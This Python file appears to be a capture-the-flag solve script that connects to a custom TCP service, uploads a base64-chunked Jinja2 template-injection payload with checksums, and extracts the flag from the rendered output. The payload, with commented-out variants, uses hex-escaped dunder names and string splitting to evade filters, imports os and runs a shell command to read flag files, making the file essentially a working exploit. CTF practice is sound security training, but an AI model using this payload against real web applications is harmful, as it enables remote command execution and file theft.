#!/usr/bin/env python3
import base64
import hashlib
import re
import socket
import sys
import zlib

PROMPT = b">> "


def recv_until_prompt(sock: socket.socket) -> str:
    data = b""
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
        if data.endswith(PROMPT):
            data = data[: -len(PROMPT)]
            break
    return data.decode(errors="ignore")


def main() -> int:
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 835

    payload = (
#       "{{cycler|attr('\\x5f\\x5finit\\x5f\\x5f')|attr('\\x5f\\x5fglobals\\x5f\\x5f')"
#       "|attr('get')('\\x5f\\x5fbuiltins\\x5f\\x5f')|attr('get')('\\x5f\\x5fim''port\\x5f\\x5f')"
#       "('o''s')|attr('po''pen')('c''at fl''ag*')|attr('re''ad')()}}"

        # r"{{cycler|attr('\x5f\x5finit\x5f\x5f')"
        # r"|attr('\x5f\x5fglobals\x5f\x5f')"
        # r"|attr('get')('\x5f\x5fbuiltins\x5f\x5f')"
        # r"|attr('get')('\x5f\x5fim'~'port\x5f\x5f')"
        # r"('o'~'s')"
        # r"|attr('po'~'pen')('c'~'at fl'~'ag*')"
        # r"|attr('re'~'ad')()"
        # r"}}"
        r"{{lipsum|attr('\x5f\x5fglobals\x5f\x5f')"
        r"|attr('get')('\x5f\x5fbuiltins\x5f\x5f')"
        r"|attr('get')('\x5f\x5fim'~'port\x5f\x5f')"
        r"('o'~'s')"
        r"|attr('po'~'pen')('c'~'at fl'~'ag*')"
        r"|attr('re'~'ad')()"
        r"}}"
    )
    encoded = base64.b64encode(payload.encode()).decode()

    chunks = [encoded[i : i + 32] for i in range(0, len(encoded), 32)]
    commands = ["AUTH guest:guest", "MODE J2"]

    for index, chunk in enumerate(chunks, 1):
        crc = f"{zlib.crc32(chunk.encode()) & 0xFFFFFFFF:08x}"
        commands.append(f"PUSH {index:04d}:{chunk}:{crc}")

    lock_digest = hashlib.sha256(encoded.encode()).hexdigest()
    commands.append(f"LOCK {lock_digest}")
    commands.append("RENDER")

    full_output = ""
    with socket.create_connection((host, port), timeout=5) as sock:
        sock.settimeout(5)
        recv_until_prompt(sock)

        for command in commands:
            sock.sendall((command + "\n").encode())
            response = recv_until_prompt(sock)
            print(f"[{command}] -> {response.strip()}")
            full_output += "\n" + response

    match = re.search(r"RAMADHANCTF\{[^}]+\}", full_output)
    if not match:
        print("FLAG_NOT_FOUND")
        return 1

    print(f"FLAG={match.group(0)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
